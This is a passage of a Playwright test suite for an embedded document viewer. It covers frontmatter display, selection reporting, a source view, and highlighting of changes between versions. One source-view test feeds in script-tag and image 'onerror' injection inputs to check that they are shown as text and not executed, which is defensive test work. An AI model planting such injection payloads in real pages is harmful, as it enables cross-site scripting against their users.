    const newer = from.replace('  -\n---', '---');
    await show(page, newer, [], framed(from, newer));
    await toggle(page, isMobile);
    await expect(card(page).locator('li.shit-removed .frontmatter-empty')).toHaveText('Empty');
  });

  for (const open of [false, true]) {
    test(`glow what a live version changed ${open ? 'in the open card, a key removed leaving it' : 'in the byline and on the closed line'}`, async ({ page, isMobile }) => {
      await loadBundle(page, code);
      const doc = await show(page, older);
      const f = await frame(page);
      if (open) await toggle(page, isMobile);
      await expect(card(page)).toBeVisible({ visible: open });
      // Noted as they come, since each goes a moment later.
      await f.evaluate(() => {
        const w = globalThis as { seen?: Set<string> };
        const seen = (w.seen = new Set<string>());
        new MutationObserver(() => {
          for (const e of document.querySelectorAll('.shit-removed')) seen.add(`removed ${e.textContent}`);
          if (document.querySelector('.frontmatter-line.shit-flash')) seen.add('line');
          const glows = [...document.querySelectorAll('.strokes .word-glow')].map((e) => e.getBoundingClientRect());
          for (const e of document.querySelectorAll('.frontmatter-byline li, .frontmatter-card > dl > div:first-child > dd')) {
            const b = e.getBoundingClientRect();
            if (b.height && glows.some((g) => g.top < b.bottom && g.bottom > b.top && g.left < b.right && g.right > b.left)) seen.add(`glow ${e.tagName}`);
          }
        }).observe(document.body, { childList: true, subtree: true, attributes: true });
      });
      const newer = older.replace('Dana', 'Sam').replace('stage: beta\n', '');
      const { glows, removals } = liveChanges(older, newer);
      const gone = removals.map((r, i) => ({ id: `gone-${i}`, start: r.at, end: r.at, removed: r.text, properties: [r.property!] }));
      await page.evaluate(([s, w, r]) => window.docFrame.version(s, w, r), [newer, glows, gone] as const);
      const seen = () => f.evaluate(() => [...(globalThis as { seen?: Set<string> }).seen!].sort());
      await expect.poll(seen).toEqual(open ? ['glow DD', 'glow LI', 'removed stagebeta'] : ['glow LI', 'line']);
      await expect(doc.locator('.shit-removed')).toHaveCount(0);
    });
  }

  test('show nothing of text a live version removed inside the closed card', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, source);
    const f = await frame(page);
    const newer = source.replace(' limits', '').replace('Paragraph 1: words', 'Paragraph 1:');
    const left = ['title: Rate', 'Paragraph 1:'].map((t) => rangeOf(t, newer));
    const struck = [' limits', ' words'].map((text, i) => ({ at: left[i].end, block: left[i], runs: [{ text, marks: [] }] }));
    // Struck text goes a moment later, so what was put in the doc is noted as it is.
    await f.evaluate(() => {
      const w = globalThis as { put?: string[] };
      w.put = [];
      new MutationObserver((ms) => ms.forEach((m) => m.addedNodes.forEach((n) => n instanceof Element && n.matches('.shit-struck') && w.put!.push(n.textContent!)))).observe(document.body, { childList: true, subtree: true });
    });
    await page.evaluate(([s, st]) => window.docFrame.version(s, [], [], [], st), [newer, struck] as const);
    await expect.poll(() => f.evaluate(() => (globalThis as { put?: string[] }).put!.map((t) => t.trim()))).toEqual(['words']);
  });

  test('let go of a value selected in the card as it closes', async ({ page }) => {
    await loadBundle(page, code);
    await show(page, source);
    await frame(page);
    // By keyboard, as a press on the heading may clear the selection by itself.
    await properties(page).press('Enter');
    const { start, end } = rangeOf('Rate limits');
    await page.evaluate(([s, e]) => window.docFrame.select(s, e), [start, end]);
    await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('Rate limits');
    await properties(page).press('Enter');
    await expect(card(page)).toBeHidden();
    await expect.poll(async () => (await reported(page)).selections.at(-1)).toBeNull();
  });

  test('stay as the owner left them through a live version, with the reading place kept, and through the source view', async ({ page, isMobile }) => {
    await loadBundle(page, code);
    await show(page, source);
    const f = await frame(page);
    await toggle(page, isMobile);
    await expect(card(page)).toBeVisible();
    await scrollBy(page, f, await paragraphTop(page, f, 'Paragraph 30:'));
    const before = await paragraphTop(page, f, 'Paragraph 30:');
    expect(Math.abs(before)).toBeLessThan(50);

    const newer = source.replace('draft: true', 'draft: false\nversion: 3\nowner: Dana').replace('# Doc', '# Doc\n\nA paragraph more.');
    await page.evaluate((s) => window.docFrame.version(s), newer);
    await expect(card(page).locator('> div')).toHaveCount(6);
    await expect(card(page)).toBeVisible();
    await expect.poll(async () => Math.abs((await paragraphTop(page, f, 'Paragraph 30:')) - before)).toBeLessThanOrEqual(2);

    await sourceView(page);
    await page.evaluate(() => window.docFrame.view('rendered'));
    await expect(card(page)).toBeVisible();
    await toggle(page, isMobile);
    await page.evaluate((s) => window.docFrame.version(s), source);
    await expect(card(page).locator('> div')).toHaveCount(4);
    await expect(card(page)).toBeHidden();
  });

  for (const open of [false, true]) {
    test(`keep their ${open ? 'open card’s heading' : 'line'} where it is on screen as a version arrives, read from its middle`, async ({ page, isMobile }) => {
      await loadBundle(page, code);
      await show(page, source);
      const f = await frame(page);
      if (open) await toggle(page, isMobile);
      await expect(card(page)).toBeVisible({ visible: open });
      const top = async () => (await properties(page).boundingBox())!.y;
      await scrollBy(page, f, (await top()) + 10);
      const before = await top();
      await page.evaluate((s) => window.docFrame.version(s), source.replace('Paragraph 2:', 'Paragraph two:'));
      await expect.poll(() => f.evaluate(() => document.body.textContent!.includes('Paragraph two:'))).toBe(true);
      // A move is told to the viewer, which scrolls by it a moment later.
      await settled(page);
      expect(Math.abs((await top()) - before)).toBeLessThanOrEqual(1);
    });
  }

  test('report a value selected as its source, a link clicked as the doc’s, and on a phone a tap on a chip as that chip', async ({ page, isMobile }) => {
    await loadBundle(page, code);
    await show(page, source);
    await toggle(page, isMobile);
    await expect(card(page)).toBeVisible();
    await frame(page);
    const { start, end } = rangeOf('Rate limits');
    await page.evaluate(([s, e]) => window.docFrame.select(s, e), [start, end]);
    await expect.poll(async () => (await reported(page)).selections.at(-1)).toMatchObject({ start, end, quote: 'Rate limits' });
    await page.evaluate(() => window.docFrame.collapse());
    await expect.poll(async () => (await reported(page)).selections.at(-1)).toBeNull();

    if (isMobile) {
      await page.evaluate(() => window.docFrame.tapSelects('sentence'));
      await card(page).getByText('reliability').tap();
      await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('reliability');
    }
    const link = page.frameLocator('iframe.doc-frame').getByRole('link', { name: 'https://example.com/rfc/42' });
    await (isMobile ? link.tap() : link.click());
    await expect.poll(async () => (await reported(page)).links).toEqual(['https://example.com/rfc/42']);
  });
});

test.describe('the author, last update and tags', () => {
  // Behind UTC, where a date read as midnight there is the day before.
  test.use({ locale: 'en-GB', timezoneId: 'Pacific/Honolulu' });

  const head = '---\nauthor: Dana Whitfield\ndate: 2026-11-14\nupdated: 2026-12-02T01:30:00Z\ntags: [api, reliability]\ndraft: true\n---\n\n';
  const paragraphs = Array.from({ length: 60 }, (_, i) => `Paragraph ${i + 1}: ${'words that fill a few lines '.repeat(4)}`).join('\n\n');
  const source = `${head}# Rate limits\n\n${paragraphs}\n`;
  const quote = async (page: Page) => (await reported(page)).selections.at(-1)?.quote;

  test('show with the properties right under the heading a doc starts with, and otherwise at its top, as does frontmatter that can’t be read', async ({ page }) => {
    await loadBundle(page, code);
    const doc = await show(page, source);
    const blocks = doc.locator('#doc > *');
    await expect(blocks.nth(0)).toHaveText('Rate limits');
    await expect(blocks.nth(1)).toHaveClass('frontmatter');
    await expect(doc.locator('.frontmatter-byline')).toHaveText('Dana Whitfield · Updated 2 Dec 2026');
    await expect(doc.getByText('2 Dec 2026', { exact: true })).toHaveAttribute('title', '2026-12-02T01:30:00Z');
    await expect(doc.locator('.frontmatter > .frontmatter-chips > li')).toHaveText(['api', 'reliability']);
    const tops = await Promise.all(['.frontmatter-byline', '.frontmatter > .frontmatter-chips', '.frontmatter-line', '#doc > p'].map(async (s) => (await doc.locator(s).first().boundingBox())!.y));
    expect(tops).toEqual([...tops].sort((a, b) => a - b));

    for (const other of [`${head}Text first.\n\n# Rate limits\n`, '---\nauthor: [Dana\n---\n\n# Rate limits\n']) {
      await show(page, other);
      await expect(blocks.nth(0)).toHaveClass('frontmatter');
      await expect(blocks.filter({ hasText: /^Rate limits$/ })).toBeVisible();
    }
  });

  test('mark a thread on a tag there and not on the closed line, and going to it leaves the card closed; with the card open, in both', async ({ page, isMobile }) => {
    await loadBundle(page, code);
    const start = source.indexOf('reliability');
    const threads = [{ id: 't1', seed: 't1', kind: 'thread' as const, start, end: start + 'reliability'.length }];
    const doc = await show(page, source, threads);
    await frame(page);
    const strokes = doc.locator('.strokes .marker.thread');
    await expect(strokes).toHaveCount(1);
    const line = doc.locator('.frontmatter-line');
    await expect(line).not.toHaveAttribute('data-highlight', /./);
    await page.evaluate(([s, h]) => window.docFrame.show(s, h, [], 'rendered', 't1'), [source, threads] as const);
    await expect.poll(async () => (await reported(page)).revealed).toContain('t1');
    await expect(line).toBeVisible();
    await (isMobile ? line.tap() : line.click());
    await expect(strokes).toHaveCount(2);
  });

  test('keep a selection dragged from the title into them, or back, to the side it was started from', async ({ page, isMobile }) => {
    await loadBundle(page, code);
    const doc = await show(page, source);
    const f = await frame(page);
    if (isMobile) {
      // Touch selects by the handles, which are the browser's own.
      for (const [backward, is] of [[false, 'limits'], [true, 'Dana']] as const) {
        await f.evaluate((backward) => {
          const [title, name] = [document.querySelector('h1')!.firstChild!, document.querySelector('.frontmatter-byline li')!.firstChild!];
          if (backward) document.getSelection()!.setBaseAndExtent(name, 4, title, 5);
          else document.getSelection()!.setBaseAndExtent(title, 5, name, 4);
        }, backward);
        await expect.poll(() => quote(page)).toBe(is);
      }
      return;
    }
    const title = (await doc.getByRole('heading').boundingBox())!;
    const name = (await doc.locator('.frontmatter-byline').getByText('Dana Whitfield').boundingBox())!;
    const edge = { x: title.x + 2, y: title.y + 15 };
    const byline = { x: name.x + 60, y: name.y + name.height / 2 };
    await page.mouse.move(edge.x, edge.y);
    await page.mouse.down();
    await page.mouse.move(byline.x, byline.y, { steps: 5 });
    await page.mouse.up();
    await expect.poll(() => quote(page)).toBe('Rate limits');
    await page.evaluate(() => window.docFrame.collapse());
    await expect.poll(() => quote(page)).toBeUndefined();
    await page.mouse.move(byline.x, byline.y);
    await page.mouse.down();
    await page.mouse.move(edge.x, edge.y, { steps: 5 });
    await page.mouse.up();
    await expect.poll(() => quote(page)).toMatch(/^Dana/);
  });

  test('a phone’s tap selects one name, the date as written, or one tag', async ({ page, isMobile }) => {
    test.skip(!isMobile, 'a tap selects on a phone alone');
    await loadBundle(page, code);
    const doc = await show(page, source);
    await frame(page);
    await page.evaluate(() => window.docFrame.tapSelects('sentence'));
    for (const [text, is] of [['Dana Whitfield', 'Dana Whitfield'], ['2 Dec 2026', '2026-12-02T01:30:00Z'], ['reliability', 'reliability']]) {
      await doc.locator('.frontmatter > ul').getByText(text).tap({ position: { x: 8, y: 8 } });
      await expect.poll(() => quote(page)).toBe(is);
      // A tap while something is selected only lets go of it.
      await page.evaluate(() => window.docFrame.collapse());
      await expect.poll(() => quote(page)).toBeUndefined();
    }
  });

  test('select a value rendered in both places in the first alone', async ({ page, isMobile }) => {
    await loadBundle(page, code);
    const doc = await show(page, source);
    const f = await frame(page);
    const line = doc.locator('.frontmatter-line');
    await (isMobile ? line.tap() : line.click());
    await expect(line).toBeHidden();
    const start = source.indexOf('reliability');
    await page.evaluate(([s, e]) => window.docFrame.select(s, e), [start, start + 'reliability'.length]);
    await expect.poll(() => quote(page)).toBe('reliability');
    expect(await f.evaluate(() => document.getSelection()!.toString())).toBe('reliability');
  });

  for (const [where, selector] of [
    ['tag under the title', '.frontmatter > .frontmatter-chips > li'],
    ['value in the open card', '.frontmatter-card .frontmatter-chips > li'],
  ]) {
    test(`keep a ${where} where it is on screen as a version arrives`, async ({ page, isMobile }) => {
      await loadBundle(page, code);
      const doc = await show(page, source);
      const f = await frame(page);
      if (where.includes('card')) {
        const line = doc.locator('.frontmatter-line');
        await (isMobile ? line.tap() : line.click());
      }
      const chip = doc.locator(selector).first();
      await expect(chip).toBeVisible();
      // Read from the chip on: the frame gets the scrolled view before the version.
      await f.evaluate(() => {
        const w = globalThis as { viewTop?: number };
        addEventListener('message', (e) => e.data?.kind === 'view' && (w.viewTop = e.data.top));
      });
      await page.evaluate((y) => window.scrollBy(0, y), (await chip.boundingBox())!.y + 4);
      const frameTop = () => page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().top);
      await expect.poll(async () => Math.abs(((await f.evaluate(() => (globalThis as { viewTop?: number }).viewTop)) ?? NaN) + (await frameTop()))).toBeLessThan(1);
      const before = (await chip.boundingBox())!.y;
      await page.evaluate((s) => window.docFrame.version(s), source.replace('# Rate limits', `# Rate limits ${'and more words in a title that wraps '.repeat(4)}`));
      await expect.poll(() => f.evaluate(() => document.body.textContent!.includes('title that wraps'))).toBe(true);
      await settled(page);
      expect(Math.abs((await chip.boundingBox())!.y - before)).toBeLessThanOrEqual(2);
    });
  }

  test('a point at the end of a doc of a heading alone is reported at the last line of the properties under it', async ({ page }) => {
    await loadBundle(page, code);
    const short = `${head}# Rate limits\n`;
    await show(page, short, [{ id: 'end', seed: '1', kind: 'point', start: short.length, end: short.length }]);
    const f = await frame(page);
    const bottom = await f.evaluate(() => Math.round(document.querySelector('.frontmatter')!.getBoundingClientRect().bottom));
    const line = async () => (await reported(page)).positions.at(-1)?.[0]?.rects[0];
    await expect.poll(async () => Math.round(((await line())?.top ?? -1) + ((await line())?.height ?? 0))).toBe(bottom);
  });
});

test('the frame shows changes: added text highlighted, removed text struck through where it was, a mark in the margin', async ({ page }) => {
  await loadBundle(page, code);
  const source = '# Doc\n\nA kept paragraph.\n\nThe new paragraph.\n\nLine one\nline two changed\n\n```js\nconst a = 2;\n```\n';
  const at = (s: string) => ({ start: source.indexOf(s), end: source.indexOf(s) + s.length });
  const changes = [
    { id: 'change-0', ...at('The new paragraph.\n'), removed: 'The *old* paragraph.\n' },
    { id: 'change-1', ...at('line two changed\n'), removed: 'line two\n' },
    { id: 'change-2', ...at('const a = 2;\n'), removed: 'const a = 1;\n' },
    { id: 'change-3', start: source.length, end: source.length, removed: 'A last paragraph.\n' },
  ];
  await show(page, source, [], changes);
  const f = await frame(page);
  await expect.poll(() => f.evaluate(() => CSS.highlights.get('shit-added')?.size)).toBe(3);
  expect(await f.evaluate(() => [...CSS.highlights.get('shit-added')!].map((r) => r.toString()))).toEqual([
    'The new paragraph.',
    'line two changed',
    'const a = 2;',
  ]);

  // Before the block that replaced it, after the block it was inside, as source inside code, last.
  const blocks = await f.evaluate(() =>
    [...document.getElementById('doc')!.children].map((e) => (e.classList.contains('shit-removed') ? `removed: ${e.innerHTML}` : e.tagName)),
  );
  expect(blocks).toEqual([
    'H1',
    'P',
    'removed: <p>The <em>old</em> paragraph.</p>',
    'P',
    'P',
    'removed: <p>line two</p>',
    'PRE',
    'removed: <pre>const a = 1;\n</pre>',
    'removed: <p>A last paragraph.</p>',
  ]);
  expect(await f.evaluate(() => getComputedStyle(document.querySelector('.shit-removed')!).textDecorationLine)).toBe('line-through');

  // Added and removed differ in lightness, not by hue alone: removed is the darker, over the page.
  const lightness = await f.evaluate(() =>
    ['--added', '--removed'].map((v) => {
      const probe = document.createElement('div');
      probe.style.background = `var(${v})`;
      document.body.append(probe);
      const [r, g, b, a = 1] = getComputedStyle(probe).backgroundColor.match(/[\d.]+/g)!.map(Number);
      probe.remove();
      const bg = matchMedia('(prefers-color-scheme: dark)').matches ? 13 : 255;
      return [r, g, b].reduce((sum, c, i) => sum + [0.2126, 0.7152, 0.0722][i] * (c * a + bg * (1 - a)), 0);
    }),
  );
  expect(Math.abs(lightness[0] - lightness[1])).toBeGreaterThan(20);

  const marks = () => f.evaluate(() => [...document.querySelectorAll('#marks .shit-mark')].map((m) => m.className));
  await expect.poll(marks).toHaveLength(7);
  // Each bar is in the room the doc leaves for them, past the gutter and left of the doc's text.
  const outside = await f.evaluate(() => {
    const doc = document.getElementById('doc')!;
    const [from, to] = [doc.getBoundingClientRect().left, doc.getBoundingClientRect().left + parseFloat(getComputedStyle(doc).paddingLeft)];
    return [...document.querySelectorAll('#marks .shit-mark')].filter((m) => {
      const r = m.getBoundingClientRect();
      return r.left < from || r.right > to;
    }).length;
  });
  expect(outside).toBe(0);
  const positions = async () => (await reported(page)).positions.at(-1)?.filter((p) => p.id.startsWith('change-'));
  await expect.poll(async () => (await positions())?.map((p) => [p.id, p.rects.length > 0])).toEqual(
    changes.map((c) => [c.id, true]),
  );
  // In document order, top to bottom.
  const tops = (await positions())!.map((p) => Math.min(...p.rects.map((r) => r.top)));
  expect(tops).toEqual([...tops].sort((a, b) => a - b));

  // Hidden, nothing of the changes stays.
  await show(page, source);
  await expect.poll(() => f.evaluate(() => CSS.highlights.get('shit-added')?.size)).toBe(0);
  expect(await f.evaluate(() => document.querySelectorAll('.shit-removed, #marks > *').length)).toBe(0);
});

// Selects from the start of text from to the end of text to, in the frame's text nodes.
async function selectText(f: Frame, from: string, to: string) {
  await f.evaluate(
    ([from, to]) => {
      const walker = document.createTreeWalker(document.getElementById('doc')!, NodeFilter.SHOW_TEXT);
      const at = (s: string, side: 'start' | 'end'): [Node, number] => {
        walker.currentNode = walker.root;
        for (let n = walker.nextNode(); n; n = walker.nextNode()) {
          const i = n.textContent!.indexOf(s);
          if (i >= 0) return [n, side === 'start' ? i : i + s.length];
        }
        throw new Error(`no ${s} in the doc`);
      };
      document.getSelection()!.setBaseAndExtent(...at(from, 'start'), ...at(to, 'end'));
    },
    [from, to],
  );
}

test('the same passage selected in the rendered doc and in its source is the same source range', async ({ page }) => {
  await loadBundle(page, code);
  const source = '# Plan\n\nWe keep sessions in **Redis** for speed.\n\n- It expires\n- after an hour.\n';
  const last = async () => (await reported(page)).selections.at(-1);

  await show(page, source);
  let f = await frame(page);
  await selectText(f, 'sessions', 'Redis');
  await expect.poll(async () => (await last())?.quote).toBe('sessions in **Redis');
  const rendered = (await last())!;
  await selectText(f, 'expires', 'after');
  await expect.poll(async () => (await last())?.quote).toBe('expires\n- after');
  const across = (await last())!;

  await sourceView(page);
  f = await frame(page);
  await selectText(f, 'sessions', 'Redis');
  await expect.poll(async () => (await last())?.quote).toBe('sessions in **Redis');
  expect([(await last())!.start, (await last())!.end]).toEqual([rendered.start, rendered.end]);
  await selectText(f, 'expires', 'after');
  await expect.poll(async () => (await last())?.quote).toBe('expires\n- after');
  expect([(await last())!.start, (await last())!.end]).toEqual([across.start, across.end]);
});

test('text selected inside a code block or a diagram is reported in the block’s own source', async ({ page }) => {
  await loadBundle(page, code);
  const fences = ['```js\nconst total = 1;\n```', '```mermaid\ngraph TD; A[Start here]-->B[Finish]\n```'];
  const source = `Before.\n\n${fences.join('\n\n')}\n\nAfter.\n`;
  await show(page, source);
  await firstDrawn(page);
  const f = await frame(page);
  for (const [text, fence] of [
    ['total', fences[0]],
    ['Start here', fences[1]],
  ]) {
    await selectText(f, text, text);
    await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toContain(text);
    const { start, end } = (await reported(page)).selections.at(-1)!;
    expect(start).toBeGreaterThanOrEqual(source.indexOf(fence));
    expect(end).toBeLessThanOrEqual(source.indexOf(fence) + fence.length);
  }
});

test('the source view shows markup as text, with line numbers, wrapping long lines', async ({ page }) => {
  const errors = collectErrors(page);
  await loadBundle(page, code);
  const lines = ['<p id="raw">raw</p>', '<script>document.body.dataset.ran = "1"</script>', '<img src="data:," onerror="document.body.dataset.ran = \'2\'">', `A long line ${'word '.repeat(200)}`];
  const doc = await show(page, lines.join('\n') + '\n', [], [], 'source');
  const f = await frame(page);
  expect(await doc.locator('.source-line').allTextContents()).toEqual(lines);
  await expect(doc.locator('#doc').locator('p, script, img')).toHaveCount(0);
  await expect(doc.getByText(lines[1])).toBeVisible();
  expect(await f.evaluate(() => document.body.dataset.ran)).toBeUndefined();
  expect(await doc.locator('.source-line').nth(1).evaluate((e) => getComputedStyle(e, '::before').content)).toBe('counter(line)');
  // The number is beside its line, and isn't part of its text.
  expect(await doc.locator('.source-line').first().evaluate((e) => e.textContent)).toBe(lines[0]);
  const long = (await doc.locator('.source-line').nth(3).boundingBox())!;
  const first = (await doc.locator('.source-line').first().boundingBox())!;
  expect(long.height).toBeGreaterThan(first.height * 2);
  expect(await f.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth)).toBe(0);
  expect(errors).toEqual([]);
});

test('the source view highlights threads and shows changes as the rendered doc does', async ({ page }) => {
  await loadBundle(page, code);
  const source = '# Doc\n\nA kept paragraph.\n\nThe new paragraph.\n';
  const at = (s: string) => ({ start: source.indexOf(s), end: source.indexOf(s) + s.length });
  const changes = [
    { id: 'change-0', ...at('The new paragraph.\n'), removed: 'The *old* paragraph.\n' },
    { id: 'change-1', start: source.length, end: source.length, removed: 'A last paragraph.\n' },
  ];
  const doc = await show(page, source, [{ id: 't1', seed: '1', kind: 'thread', ...at('kept paragraph') }], changes, 'source');
  const f = await frame(page);
  await expect.poll(() => f.evaluate(() => CSS.highlights.get('shit-thread')?.size)).toBe(1);
  expect(await f.evaluate(() => [...CSS.highlights.get('shit-thread')!][0].toString())).toBe('kept paragraph');
  expect(await f.evaluate(() => [...CSS.highlights.get('shit-added')!].map((r) => r.toString()))).toEqual(['The new paragraph.']);

  const rows = await f.evaluate(() =>
    [...document.getElementById('doc')!.children].map((e) => (e.classList.contains('shit-removed') ? `removed: ${e.textContent}` : e.textContent)),
  );
  expect(rows).toEqual(['# Doc', '', 'A kept paragraph.', '', 'removed: The *old* paragraph.', 'The new paragraph.', 'removed: A last paragraph.']);
  await expect(doc.locator('.shit-removed').first()).toHaveCSS('text-decoration-line', 'line-through');
  // Removed rows carry no line number.
  expect(await doc.locator('.shit-removed').first().evaluate((e) => getComputedStyle(e, '::before').content)).toBe('none');

  await expect.poll(() => f.evaluate(() => document.querySelectorAll('#marks .shit-mark').length)).toBe(3);
  const positions = async () => (await reported(page)).positions.at(-1);
  await expect.poll(async () => (await positions())?.map((p) => [p.id, p.rects.length > 0])).toEqual([
    ['t1', true],
    ['change-0', true],
    ['change-1', true],
  ]);
});

test('the blocks a new version changed glow, then look as before, in both views and with reduced motion', async ({ page }) => {
  await loadBundle(page, code);
  const before = '# Doc\n\nKept.\n\nOld paragraph.\n\n- one\n- two\n\n| a | b |\n| - | - |\n| 1 | 2 |\n| 3 | 4 |\n\n```js\nconst a = 1;\n```\n';
  const source = before
    .replace('# Doc', '# Doc, renamed')
    .replace('Old paragraph.', 'New paragraph.')
    .replace('- two', '- two, changed')
    .replace('| 3 | 4 |', '| 3 | 5 |')
    .replace('const a = 1;', 'const a = 2;');
  const at = (s: string) => ({ start: source.indexOf(s), end: source.indexOf(s) + s.length });
  const changed = ['# Doc, renamed\n', 'New paragraph.\n', '- two, changed\n', '| 3 | 5 |\n', 'const a = 2;\n'];
  // Where text was only removed, nothing glows.
  const ranges = [...changed.map(at), { start: source.indexOf('Kept.'), end: source.indexOf('Kept.') }];

  await show(page, before);
  const f = await frame(page);
  // The glowing blocks, their glows held at their start so the test doesn't race them.
  const glowing = () =>
    f.evaluate(() =>
      [...document.querySelectorAll('.shit-flash')].map((e) => {
        for (const a of e.getAnimations()) {
          a.pause();
          a.currentTime = 0;
        }
        return `${e.tagName}: ${e.textContent!.trim().replace(/\s+/g, ' ')}`;
      }),
    );
  const glow = () =>
    f.evaluate(() => {
      const e = document.querySelector('.shit-flash')!;
      const probe = document.body.appendChild(document.createElement('i'));
      probe.style.color = 'var(--marker)';
      const marker = getComputedStyle(probe).color;
      probe.remove();
      return { animation: getComputedStyle(e).animationName, marker: getComputedStyle(e).backgroundColor === marker };
    });
  // Ends the glows as if their time had passed.
  const end = () => f.evaluate(() => document.getAnimations().forEach((a) => a.finish()));
  const background = (selector: string) => f.evaluate((s) => getComputedStyle(document.querySelector(s)!).backgroundColor, selector);
  const settled = { p: await background('p'), pre: await background('pre') };
  const flash = (view: 'rendered' | 'source') =>
    page.evaluate(([s, v, r]) => window.docFrame.show(s, [], [], v, undefined, r), [source, view, ranges] as const);

  await flash('rendered');
  await expect.poll(glowing).toEqual(['H1: Doc, renamed', 'P: New paragraph.', 'LI: two, changed', 'TR: 3 5', 'PRE: const a = 2;']);
  expect(await glow()).toEqual({ animation: 'shit-flash', marker: true });
  await end();
  await expect.poll(glowing).toEqual([]);
  expect({ p: await background('p'), pre: await background('pre') }).toEqual(settled);

  await flash('source');
  await expect.poll(glowing).toEqual(changed.map((l) => `DIV: ${l.trim()}`));
  await end();
  await expect.poll(glowing).toEqual([]);

  await page.emulateMedia({ reducedMotion: 'reduce' });
  await flash('rendered');
  await expect.poll(glowing).toHaveLength(changed.length);
  expect(await glow()).toEqual({ animation: 'shit-flash-tint', marker: true });
  await end();
  await expect.poll(glowing).toEqual([]);
});

test('a changed diagram glows whole once drawn, and a passage Show changes shows removed inside a changed range glows nothing', async ({ page }) => {
  await loadBundle(page, code);
  const before = 'First.\n\nGone.\n\nLast.\n\n```mermaid\ngraph TD; A-->B\n```\n';
  const source = 'First, changed.\n\nLast, changed.\n\n```mermaid\ngraph TD; A-->C\n```\n';
  const at = (s: string) => ({ start: source.indexOf(s), end: source.indexOf(s) + s.length });
  // As a version that arrived while the tab was hidden: one range over both paragraphs, with the
  // passage removed since the version last seen shown between them.
  const changes = [{ id: 'change-0', start: source.indexOf('Last'), end: source.indexOf('Last'), removed: 'Gone.\n' }];
  const ranges = [at('First, changed.\n\nLast, changed.\n'), at('graph TD; A-->C\n')];

  await show(page, before);
  await firstDrawn(page);
  const f = await frame(page);
  await page.evaluate(([s, c, r]) => window.docFrame.show(s, [], c, 'rendered', undefined, r), [source, changes, ranges] as const);
  // Held at their start, so the glows outlast the drawing.
  const glowing = () =>
    f.evaluate(() =>
      [...document.querySelectorAll('.shit-flash')].map((e) => {
        for (const a of e.getAnimations()) {
          a.pause();
          a.currentTime = 0;
        }
        return `${e.className.replace('shit-flash', '').trim() || e.tagName}: ${e.checkVisibility() ? 'shown' : 'hidden'}`;
      }),
    );
  await expect.poll(glowing).toEqual(['P: shown', 'P: shown', 'mermaid-block: shown']);
  await expect(page.frameLocator('iframe.doc-frame').locator('.mermaid-diagram svg')).toBeVisible();
  expect(await glowing()).toEqual(['P: shown', 'P: shown', 'mermaid-block: shown']);
  expect(await f.evaluate(() => document.querySelector('.shit-removed p')!.textContent)).toBe('Gone.');
});

test('the words a live version changed glow in the strokes layer, then go, in both views and with reduced motion', async ({ page }) => {
  await loadBundle(page, code);
  const before = 'Intro.\n\nThe cat sat on the mat.\n\n- one\n  two cat\n\n```js\nconst a = 1;\nkeep();\n```\n\n```mermaid\ngraph TD; A-->B\n```\n';
  const source = before.replace('The cat', 'The dog').replace('two cat', 'two dog').replace('const a = 1;', 'const a = 2;').replace('A-->B', 'A-->C');
  await show(page, before);
  await firstDrawn(page);
  const f = await frame(page);
  // The test ends the glows rather than the clock: their strokes are held as they're drawn, and don't age, as a
  // redraw, such as for a diagram drawn late on a loaded machine, would leave out a glow that's over.
  await f.evaluate(() => {
    const now = performance.now();
    performance.now = () => now;
    new MutationObserver(() => {
      for (const s of document.querySelectorAll('.marker.word-glow')) s.getAnimations().forEach((a) => a.pause());
    }).observe(document, { subtree: true, childList: true });
  });

  // The text under each glow stroke, by the strokes' boxes.
  const glowing = () =>
    f.evaluate(() => {
      const strokes = [...document.querySelectorAll('.marker.word-glow')];
      const chars: { c: string; x: number; y: number }[] = [];
      const walker = document.createTreeWalker(document.getElementById('doc')!, NodeFilter.SHOW_TEXT);
      for (let n = walker.nextNode() as Text | null; n; n = walker.nextNode() as Text | null) {
        for (let i = 0; i < n.length; i++) {
          const r = document.createRange();
          r.setStart(n, i);
          r.setEnd(n, i + 1);
          const [b] = r.getClientRects();
          if (b) chars.push({ c: n.data[i], x: b.left + b.width / 2, y: b.top + b.height / 2 });
        }
      }
      return strokes.map((s) => {
        const b = s.getBoundingClientRect();
        // Less the margins a stroke takes around its line's text.
        return chars.filter((c) => c.x > b.left + 4 && c.x < b.right - 4 && c.y > b.top && c.y < b.bottom).map((c) => c.c).join('');
      });
    });
  const textNodes = () =>
    f.evaluate(() => {
      const walker = document.createTreeWalker(document.querySelector('#doc > p:nth-of-type(2)')!, NodeFilter.SHOW_TEXT);
      let n = 0;
      while (walker.nextNode()) n++;
      return n;
    });
  const animation = () => f.evaluate(() => getComputedStyle(document.querySelector('.marker.word-glow')!).animationName);
  // Ends the glows until none is left: a redraw draws them again, held.
  const gone = () =>
    expect
      .poll(() =>
        f.evaluate(() => {
          document.getAnimations().forEach((a) => a.finish());
          return document.querySelectorAll('.marker.word-glow').length;
        }),
      )
      .toBe(0);
  const arrive = async (older: string, newer: string, view: 'rendered' | 'source') => {
    await show(page, older, [], [], view);
    await page.evaluate(([s, w]) => window.docFrame.version(s, w), [newer, liveChanges(older, newer).glows] as const);
  };

  await arrive(before, source, 'rendered');
  await expect.poll(glowing).toEqual(['dog', 'dog', 'const a = 2;']);
  expect(await animation()).toBe('shit-glow');
  // No text node is split, and no block glows but the diagram, which glows whole.
  expect(await textNodes()).toBe(1);
  await expect(page.frameLocator('iframe.doc-frame').locator('.shit-flash')).toHaveClass(/mermaid-block/);
  await gone();

  await arrive(before, source, 'source');
  await expect.poll(glowing).toEqual(['dog', 'dog', 'const a = 2;', '```mermaid', 'graph TD; A-->C', '```']);
  await gone();

  await page.emulateMedia({ reducedMotion: 'reduce' });
  await arrive(before, source, 'rendered');
  await expect.poll(glowing).toEqual(['dog', 'dog', 'const a = 2;']);
  expect(await animation()).toBe('shit-glow-tint');
});

test('a change with no text of its own, such as to an image or a footnote mark, glows the block holding it, and is placed there', async ({ page }) => {
  await loadBundle(page, code);
  const f = page.frameLocator('iframe.doc-frame');
  // The blocks glowing, held at their start.
  const glowing = () =>
    f.locator('body').evaluate(() =>
      [...document.querySelectorAll('.shit-flash')].map((e) => {
        for (const a of e.getAnimations()) a.pause();
        return `${e.tagName}: ${e.textContent!.trim()}`;
      }),
    );
  for (const [before, source, block] of [
